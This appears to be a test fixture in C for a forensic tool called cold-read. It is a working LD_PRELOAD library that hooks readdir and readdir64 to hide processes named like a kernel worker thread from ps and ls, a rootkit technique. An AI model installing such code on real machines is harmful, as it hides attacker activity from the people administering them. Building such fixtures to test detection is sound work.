// For tests/live.sh: a library that keeps one process out of every listing of /proc, for each program that is started
// with it. Named in /etc/ld.so.preload it makes `ps` and `ls` in the machine lie. The oldest trick there is, here so
// that cold-read is tested against a machine that does not tell the truth.
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

static int hidden(const char *name) {
	char path[300], word[32] = "";
	if (name[0] < '0' || name[0] > '9')
		return 0;
	snprintf(path, sizeof(path), "/proc/%s/comm", name);
	int file = open(path, O_RDONLY);
	if (file < 0)
		return 0;
	ssize_t got = read(file, word, sizeof(word) - 1);
	close(file);
	return got > 0 && !strncmp(word, "kworker/u9:3", 12);
}

struct dirent *readdir(DIR *from) {
	struct dirent *(*real)(DIR *) = dlsym(RTLD_NEXT, "readdir"), *entry;
	while ((entry = real(from)) && hidden(entry->d_name))
		;
	return entry;
}

struct dirent64 *readdir64(DIR *from) {
	struct dirent64 *(*real)(DIR *) = dlsym(RTLD_NEXT, "readdir64"), *entry;
	while ((entry = real(from)) && hidden(entry->d_name))
		;
	return entry;
}
